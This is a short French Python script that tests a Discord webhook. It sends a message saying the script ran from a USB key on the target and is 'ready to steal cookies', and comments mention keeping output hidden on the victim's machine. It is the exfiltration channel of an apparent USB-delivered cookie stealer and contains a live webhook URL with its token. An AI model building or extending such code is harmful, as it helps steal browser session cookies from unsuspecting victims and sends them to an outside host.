# test.py - Version test simple : envoie juste un message au webhook

import urllib.request
import json

# Remplace par TON VRAI webhook Discord
WEBHOOK_URL = "https://discord.com/api/webhooks/1459333637093851282/saAB7vkKDgrnUhx9Sm3xNQApr4hYAqiKp-xm82efMSLFONDwCJtjBleh3De4ad_nX5v3"

def send_test_message():
    message = {
        "content": "**Test réussi depuis la machine !** 🚀\nLe script Python s'est exécuté correctement via la clé USB.\nDate : 10 janvier 2026\nPrêt pour voler les cookies ! 😈"
    }
    
    try:
        data = json.dumps(message).encode('utf-8')
        req = urllib.request.Request(
            WEBHOOK_URL,
            data=data,
            headers={"Content-Type": "application/json"},
            method="POST"
        )
        with urllib.request.urlopen(req) as response:
            if response.getcode() == 204:
                print("Message envoyé avec succès !")  # Visible seulement si tu testes localement
            else:
                print("Erreur HTTP :", response.getcode())
    except Exception as e:
        print("Erreur envoi :", str(e))  # Pas visible sur la cible, mais utile pour debug local

if __name__ == "__main__":
    send_test_message()
